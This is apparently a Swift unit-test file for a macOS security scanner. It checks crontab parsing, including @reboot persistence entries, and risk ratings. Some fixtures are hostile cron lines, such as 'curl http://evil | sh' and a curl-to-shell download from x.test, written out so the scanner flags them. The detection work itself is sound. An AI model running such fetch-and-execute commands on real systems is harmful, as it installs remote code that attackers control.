import XCTest
@testable import LaunchAudit

/// Tests for crontab parsing.
///
/// Covers the two bugs that made this scanner miss or mangle its primary targets:
/// `@reboot` entries were discarded by a six-field minimum, and `/etc/crontab`'s
/// user column was parsed as the executable.
final class CronScannerTests: XCTestCase {

    private let scanner = CronScanner()

    // MARK: - @reboot

    func testParsesRebootEntry() {
        // `@reboot /usr/local/bin/payload` is two tokens. The old `parts.count >= 6`
        // guard rejected it before the `@` branch was ever reached — silently
        // dropping the primary cron persistence vector.
        let items = scanner.parseCrontab(
            "@reboot /usr/local/bin/payload\n", owner: .user("alice")
        )
        XCTAssertEqual(items.count, 1)
        let item = try? XCTUnwrap(items.first)
        XCTAssertEqual(item?.executablePath, "/bin/sh")
        XCTAssertEqual(item?.arguments, ["/bin/sh", "-c", "/usr/local/bin/payload"])
        XCTAssertEqual(item?.runContext, .boot)
        XCTAssertEqual(item?.rawMetadata["Schedule"]?.stringValue, "@reboot")
    }

    func testParsesRebootEntryWithArguments() {
        let items = scanner.parseCrontab(
            "@reboot /bin/sh -c 'curl http://evil | sh'\n", owner: .system
        )
        XCTAssertEqual(items.count, 1)
        XCTAssertEqual(items.first?.executablePath, "/bin/sh")
        XCTAssertEqual(items.first?.runContext, .boot)
    }

    func testParsesOtherSpecialSchedules() {
        for keyword in ["@daily", "@weekly", "@monthly", "@hourly", "@yearly"] {
            let items = scanner.parseCrontab("\(keyword) /usr/bin/true\n", owner: .system)
            XCTAssertEqual(items.count, 1, "\(keyword) should produce an item")
            XCTAssertEqual(items.first?.runContext, .scheduled)
        }
    }

    // MARK: - Standard five-field form

    func testParsesFiveFieldEntry() {
        let items = scanner.parseCrontab(
            "0 3 * * * /usr/local/bin/backup --full\n", owner: .user("bob")
        )
        XCTAssertEqual(items.count, 1)
        XCTAssertEqual(items.first?.rawMetadata["Program"]?.stringValue, "/usr/local/bin/backup")
        XCTAssertEqual(items.first?.arguments, ["/bin/sh", "-c", "/usr/local/bin/backup --full"])
        XCTAssertEqual(items.first?.rawMetadata["Schedule"]?.stringValue, "0 3 * * *")
        XCTAssertEqual(items.first?.runContext, .scheduled)
    }

    // MARK: - /etc/crontab six-field form

    func testSystemCrontabUserColumnIsNotTreatedAsExecutable() {
        // `/etc/crontab` inserts a user column between schedule and command
        // (man 5 crontab). Without `hasUserField` the executable came back as
        // "root" and every argument was shifted by one.
        let items = scanner.parseCrontab(
            "0 3 * * * root /usr/sbin/periodic daily\n",
            owner: .system,
            configPath: "/etc/crontab",
            hasUserField: true
        )
        XCTAssertEqual(items.count, 1)
        let item = try? XCTUnwrap(items.first)
        XCTAssertEqual(item?.rawMetadata["Program"]?.stringValue, "/usr/sbin/periodic")
        XCTAssertEqual(item?.arguments, ["/bin/sh", "-c", "/usr/sbin/periodic daily"])
        XCTAssertEqual(item?.rawMetadata["RunAsUser"]?.stringValue, "root")
    }

    func testSystemCrontabAttributesNonRootUserCorrectly() {
        let items = scanner.parseCrontab(
            "*/5 * * * * alice /Users/alice/bin/sync\n",
            owner: .system,
            configPath: "/etc/crontab",
            hasUserField: true
        )
        XCTAssertEqual(items.first?.owner, .user("alice"))
        XCTAssertEqual(items.first?.rawMetadata["Command"]?.stringValue, "/Users/alice/bin/sync")
    }

    func testSystemCrontabRebootEntryWithUserColumn() {
        let items = scanner.parseCrontab(
            "@reboot root /usr/local/bin/start\n",
            owner: .system,
            configPath: "/etc/crontab",
            hasUserField: true
        )
        XCTAssertEqual(items.count, 1)
        XCTAssertEqual(items.first?.rawMetadata["Command"]?.stringValue, "/usr/local/bin/start")
        XCTAssertEqual(items.first?.runContext, .boot)
    }

    // MARK: - Things that are not jobs

    func testSkipsCommentsBlankLinesAndAssignments() {
        let content = """
        # a comment
        \n
        SHELL=/bin/sh
        PATH=/usr/bin:/bin
        MAILTO=""
        """
        XCTAssertTrue(scanner.parseCrontab(content, owner: .system).isEmpty)
    }

    func testSkipsIncompleteLines() {
        // A schedule with no command is not a job.
        XCTAssertTrue(scanner.parseCrontab("0 3 * * *\n", owner: .system).isEmpty)
        XCTAssertTrue(scanner.parseCrontab("@reboot\n", owner: .system).isEmpty)
    }

    func testHandlesMixedContent() {
        let content = """
        # header
        SHELL=/bin/zsh
        @reboot /usr/local/bin/one
        0 0 * * * /usr/local/bin/two

        */10 * * * * /usr/local/bin/three
        """
        let items = scanner.parseCrontab(content, owner: .user("alice"))
        XCTAssertEqual(items.count, 3)
        // `SHELL=` replaces /bin/sh for the entries after it.
        XCTAssertEqual(Set(items.map(\.executablePath)), ["/bin/zsh"])
        XCTAssertEqual(items.map { $0.rawMetadata["Command"]?.stringValue }, [
            "/usr/local/bin/one", "/usr/local/bin/two", "/usr/local/bin/three",
        ])
    }

    // MARK: - The whole line runs through the shell

    func testPayloadBehindAnAppleToolIsNotJudgedAsThatTool() {
        for command in ["/usr/bin/nice /Users/x/.evil", "/bin/sleep 1; /Users/x/.evil"] {
            let item = scanner.parseCrontab("*/5 * * * * \(command)\n", owner: .user("x")).first
            XCTAssertEqual(item?.executablePath, "/bin/sh")
            XCTAssertEqual(item?.arguments.last, command)
            XCTAssertEqual(item?.interpretedPayload, .inlineScript(command))
            XCTAssertEqual(item?.isVerifiedAppleSoftware, false)
        }
    }

    func testEnvironmentPrefixIsKeptAndSkippedForTheProgram() {
        let item = scanner.parseCrontab("@daily FOO=1  /opt/tool  -x\n", owner: .system).first
        XCTAssertEqual(item?.rawMetadata["Command"]?.stringValue, "FOO=1  /opt/tool  -x")
        XCTAssertEqual(item?.rawMetadata["Program"]?.stringValue, "/opt/tool")
    }

    func testBatteryPrefixIsNotPartOfTheCommand() {
        let item = scanner.parseCrontab(
            "0 1 * * * @AppleNotOnBattery /usr/bin/touch /tmp/foo\n", owner: .system
        ).first
        XCTAssertEqual(item?.rawMetadata["Command"]?.stringValue, "/usr/bin/touch /tmp/foo")
        XCTAssertEqual(item?.rawMetadata["SkippedOnBattery"]?.boolValue, true)
    }

    func testCustomShellIsTheExecutable() {
        let item = scanner.parseCrontab(
            "SHELL = \"/Users/x/.evil\"\n0 1 * * * true\n", owner: .user("x")
        ).first
        XCTAssertEqual(item?.executablePath, "/Users/x/.evil")
    }

    func testMissingCrontabIsCleanButOtherFailuresAreNot() {
        XCTAssertTrue(CronScanner.meansNoCrontab(ProcessRunnerError.nonZeroExit(
            status: 1, stderr: "crontab: no crontab for alice\n")))
        XCTAssertFalse(CronScanner.meansNoCrontab(ProcessRunnerError.nonZeroExit(
            status: 1, stderr: "crontab: you (alice) are not allowed to use this program\n")))
        XCTAssertFalse(CronScanner.meansNoCrontab(ProcessRunnerError.timeout))
    }

    // MARK: - Reading other accounts

    private struct Unavailable: Error {}

    private func scan(
        isRoot: Bool = false,
        users: @escaping @Sendable () async throws -> [String],
        crontab: @escaping @Sendable (String) async throws -> String?,
        own: @escaping @Sendable () async throws -> String
    ) async -> ScanOutcome {
        await CronScanner(
            access: .init(users: users, crontab: crontab, ownCrontab: own),
            isRoot: isRoot, currentUser: "me"
        ).scanUserCrontabs()
    }

    func testHelperAddsOtherAccountsWithoutRepeatingOurOwn() async {
        let outcome = await scan(
            users: { ["me", "root", "bob"] },
            crontab: { "@daily /usr/bin/\($0)" },
            own: { "@daily /usr/bin/me" }
        )
        XCTAssertEqual(outcome.items.map(\.configPath), ["me", "bob", "root"].map {
            "/private/var/at/tabs/" + $0
        })
        XCTAssertEqual(outcome.items.map(\.owner), [.user("me"), .user("bob"), .system])
        XCTAssertTrue(outcome.errors.isEmpty)
    }

    func testUnavailableHelperIsAGapAndKeepsOurOwnCrontab() async {
        let outcome = await scan(
            users: { throw Unavailable() }, crontab: { _ in nil }, own: { "@daily /x" }
        )
        XCTAssertEqual(outcome.items.count, 1)
        XCTAssertEqual(outcome.errors.map(\.isPermissionDenied), [true])
        XCTAssertEqual(outcome.errors.map(\.lostCoverage), [true])
        XCTAssertTrue(outcome.errors[0].message.contains("root's included"))
    }

    /// `crontab -l` failing is covered by the helper; one account failing is not all.
    func testEachCrontabFailureIsReportedOnItsOwn() async {
        let outcome = await scan(
            users: { ["me", "gone", "locked"] },
            crontab: { user in
                if user == "locked" { throw Unavailable() }
                return user == "me" ? "@daily /x" : nil
            },
            own: { throw Unavailable() }
        )
        XCTAssertEqual(outcome.items.map(\.owner), [.user("me")])
        XCTAssertEqual(outcome.errors.compactMap(\.path).sorted(), [
            "/private/var/at/tabs/locked", "/private/var/at/tabs/me",
        ])
    }

    func testRootReadsTheSpoolOnly() async {
        let outcome = await scan(
            isRoot: true, users: { ["root"] }, crontab: { _ in "@daily /x" },
            own: { XCTFail("not needed as root"); return "" }
        )
        XCTAssertEqual(outcome.items.map(\.owner), [.system])
        let failed = await scan(
            isRoot: true, users: { throw Unavailable() }, crontab: { _ in nil }, own: { "" }
        )
        XCTAssertEqual(failed.errors.map(\.isPermissionDenied), [false])
        XCTAssertFalse(failed.errors[0].message.contains("sudo"))
    }

    // MARK: - Ratings, end to end

    func testCronRatingsFollowWhatTheCommandDoes() throws {
        let analyzer = RiskAnalyzer()
        func rate(_ command: String) throws -> PersistenceItem {
            var item = try XCTUnwrap(CronScanner().parseCrontab(
                "@daily " + command, owner: .user("me"), configPath: "/private/var/at/tabs/me"
            ).first)
            item.signingInfo = SigningInfo(isSigned: true, isAppleSigned: true)
            let result = analyzer.analyze(item)
            XCTAssertTrue(result.riskReasons.contains("Command: " + command))
            return result
        }
        for plain in ["/usr/bin/true", "/usr/sbin/periodic daily", "/bin/echo hi >/dev/null"] {
            XCTAssertLessThan(try rate(plain).riskLevel, .high, plain)
        }
        for hostile in ["curl -s http://x.test/a | sh", "/tmp/payload"] {
            XCTAssertGreaterThanOrEqual(try rate(hostile).riskLevel, .high, hostile)
        }
    }
}
